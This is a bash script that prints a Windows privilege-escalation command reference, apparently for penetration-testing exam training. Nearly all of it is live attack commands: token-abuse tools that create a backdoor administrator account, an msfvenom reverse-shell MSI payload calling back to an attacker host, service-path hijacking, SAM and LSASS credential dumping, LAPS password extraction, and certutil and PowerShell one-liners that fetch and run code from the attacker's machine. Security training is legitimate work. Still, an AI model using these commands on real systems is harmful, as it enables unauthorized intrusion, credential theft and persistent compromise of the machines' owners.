#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Windows PrivEsc Command Reference
#
# Usage (on Kali - generates the commands to run on Windows):
#   ./windows_privesc.sh [LHOST] [LPORT]
#
# Covers: Token privileges, Potatoes, Unquoted service paths,
#         Registry AlwaysInstallElevated, Weak service perms,
#         Credential hunting, LAPS, Active Directory PrivEsc
#
# Authorized penetration-testing / exam environments only.
# ============================================================

set -u

LHOST="${1:-YOUR_KALI_IP}"
LPORT="${2:-4444}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "============================================================"
echo "       WINDOWS PRIVILEGE ESCALATION REFERENCE"
echo "============================================================"
echo -e "${NC}"
echo "LHOST: $LHOST  |  LPORT: $LPORT"
echo

# ─────────────────────────────────────────────
# SECTION 1: Initial Situational Awareness
# ─────────────────────────────────────────────
label "1. SITUATIONAL AWARENESS (Run First)"
echo "  whoami /all                             # Current user + privileges"
echo "  net user %username%                     # User details"
echo "  net localgroup Administrators           # Who is admin?"
echo "  systeminfo                              # OS, patches, architecture"
echo "  systeminfo | findstr /B /C:'OS Name' /C:'OS Version'"
echo "  wmic qfe list brief | sort              # Installed patches"
echo "  wmic os get Caption,Version,BuildNumber"
echo "  ipconfig /all                           # Network interfaces"
echo "  route print                             # Routing table (pivoting!)"
echo "  netstat -ano                            # Listening ports (internal!)"
echo

# ─────────────────────────────────────────────
# SECTION 2: Token Privileges
# ─────────────────────────────────────────────
label "2. TOKEN PRIVILEGES (whoami /priv)"
echo "  # Key dangerous privileges:"
echo "  SeImpersonatePrivilege  → Potato attacks (JuicyPotato, PrintSpoofer, GodPotato)"
echo "  SeAssignPrimaryToken    → Potato attacks"
echo "  SeBackupPrivilege       → Read any file (SAM/NTDS.dit)"
echo "  SeRestorePrivilege      → Write any file"
echo "  SeTakeOwnershipPriv     → Take ownership of any object"
echo "  SeDebugPrivilege        → Dump LSASS memory (Mimikatz)"
echo "  SeLoadDriverPrivilege   → Load malicious kernel driver"
echo
echo "  # JuicyPotato (Windows 2016/2019 ≤ 1809):"
echo "  JuicyPotato.exe -l 1337 -p cmd.exe -t * -c {CLSID}"
echo
echo "  # PrintSpoofer (Windows 10 / Server 2019):"
echo "  PrintSpoofer.exe -i -c cmd.exe"
echo
echo "  # GodPotato (Most modern Windows):"
echo "  GodPotato.exe -cmd 'cmd /c whoami'"
echo "  GodPotato.exe -cmd \"cmd /c net user hacker P@ssw0rd /add && net localgroup Administrators hacker /add\""
echo

# ─────────────────────────────────────────────
# SECTION 3: Unquoted Service Paths
# ─────────────────────────────────────────────
label "3. UNQUOTED SERVICE PATHS"
echo "  # Find unquoted paths:"
echo "  wmic service get name,displayname,pathname,startmode | findstr /i /v 'C:\\Windows\\' | findstr /i /v '\"'"
echo
echo "  sc qc \"<ServiceName>\"                   # Check service config"
echo "  icacls \"C:\\Program Files\\Vulnerable\"    # Check write permissions"
echo "  # If writable: drop malicious binary at unquoted path segment"
echo "  sc stop <ServiceName> && sc start <ServiceName>"
echo

# ─────────────────────────────────────────────
# SECTION 4: Weak Service Permissions
# ─────────────────────────────────────────────
label "4. WEAK SERVICE PERMISSIONS"
echo "  # Check service DACL with accesschk:"
echo "  accesschk.exe -uwcqv \"Everyone\" *"
echo "  accesschk.exe -uwcqv \"Authenticated Users\" *"
echo "  accesschk.exe -uwcqv \"BUILTIN\\Users\" *"
echo
echo "  # If service binary path is writable:"
echo "  sc config <ServiceName> binpath= \"C:\\path\\to\\malicious.exe\""
echo "  sc stop <ServiceName> && sc start <ServiceName>"
echo

# ─────────────────────────────────────────────
# SECTION 5: Registry PrivEsc
# ─────────────────────────────────────────────
label "5. REGISTRY PRIVILEGE ESCALATION"
echo "  # AlwaysInstallElevated (installs MSI as SYSTEM):"
echo "  reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated"
echo "  reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated"
echo
echo "  # If both are 1, generate MSI payload:"
echo "  msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f msi -o evil.msi"
echo "  msiexec /quiet /qn /i evil.msi"
echo
echo "  # Stored credentials in registry:"
echo "  reg query HKLM /f password /t REG_SZ /s"
echo "  reg query HKCU /f password /t REG_SZ /s"
echo "  reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\""
echo

# ─────────────────────────────────────────────
# SECTION 6: Credential Hunting
# ─────────────────────────────────────────────
label "6. CREDENTIAL HUNTING"
echo "  # Search for passwords in files:"
echo "  findstr /si password *.txt *.ini *.config *.xml"
echo "  dir /s /b *pass* *cred* *vnc* *.config 2>nul"
echo
echo "  # SAM / SYSTEM (offline hash extraction):"
echo "  reg save HKLM\\SAM C:\\Temp\\sam.hive"
echo "  reg save HKLM\\SYSTEM C:\\Temp\\system.hive"
echo "  # On Kali: impacket-secretsdump -sam sam.hive -system system.hive LOCAL"
echo
echo "  # Dump LSASS (requires SeDebugPrivilege):"
echo "  # Method 1 (Task Manager): Right-click lsass.exe > Create Dump File"
echo "  # Method 2 (ProcDump):     procdump.exe -ma lsass.exe lsass.dmp"
echo "  # On Kali: pypykatz lsa minidump lsass.dmp"
echo
echo "  # Windows Credential Manager:"
echo "  cmdkey /list"
echo "  runas /savecred /user:admin cmd"
echo

# ─────────────────────────────────────────────
# SECTION 7: Scheduled Tasks
# ─────────────────────────────────────────────
label "7. SCHEDULED TASKS"
echo "  schtasks /query /fo LIST /v | findstr /i 'task name\\|run as\\|status'"
echo "  # Look for tasks running as SYSTEM with writable scripts/binaries"
echo "  icacls C:\\path\\to\\script.bat"
echo

# ─────────────────────────────────────────────
# SECTION 8: LAPS (Local Admin Password Solution)
# ─────────────────────────────────────────────
label "8. LAPS (If AD environment)"
echo "  # Check if LAPS is installed on target:"
echo "  reg query \"HKLM\\SOFTWARE\\Policies\\Microsoft Services\\AdmPwd\" /v AdmPwdEnabled"
echo
echo "  # From domain machine with read rights (PowerShell):"
echo "  Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Select Name,ms-Mcs-AdmPwd"
echo
echo "  # From Kali via LDAP:"
echo "  ldapsearch -x -H ldap://<DC_IP> -D 'user@domain.local' -w 'pass' -b 'DC=domain,DC=local' '(ms-MCS-AdmPwd=*)' ms-MCS-AdmPwd"
echo

# ─────────────────────────────────────────────
# SECTION 9: Useful Tools to Transfer
# ─────────────────────────────────────────────
label "9. TOOLS TO UPLOAD TO TARGET"
echo "  # Recommended toolkit for Windows PrivEsc:"
echo "  winPEAS.exe          → Comprehensive automated scan"
echo "  Seatbelt.exe         → Security configuration auditing"
echo "  PowerUp.ps1          → PowerShell PrivEsc checks"
echo "  SharpUp.exe          → C# version of PowerUp"
echo "  accesschk.exe        → Sysinternals service/file permission check"
echo "  JuicyPotato.exe      → SeImpersonate token abuse"
echo "  PrintSpoofer.exe     → Modern SeImpersonate exploit"
echo "  GodPotato.exe        → Universal potato for modern Windows"
echo
echo "  # Quick file transfer from Kali:"
echo "  # Kali:   python3 -m http.server 8080"
echo "  # Target: certutil -urlcache -split -f http://$LHOST:8080/winpeas.exe C:\\Temp\\wp.exe"
echo "  # Target: powershell -c \"(New-Object Net.WebClient).DownloadFile('http://$LHOST:8080/winpeas.exe','C:\\Temp\\wp.exe')\""
echo

# ─────────────────────────────────────────────
# SECTION 10: Quick WinPEAS One-Liner
# ─────────────────────────────────────────────
label "10. AUTOMATED SCAN: WinPEAS"
echo "  # Run WinPEAS in memory (no file on disk):"
echo "  powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://$LHOST:8080/winPEAS.ps1')\""
echo
echo "  # Or from Metasploit post module:"
echo "  use post/multi/recon/local_exploit_suggester"
echo "  set SESSION <SESSION_ID>"
echo "  run"
echo

ok "Windows PrivEsc reference displayed."
ok "Transfer linux_privesc.sh to target once you have a Linux shell."
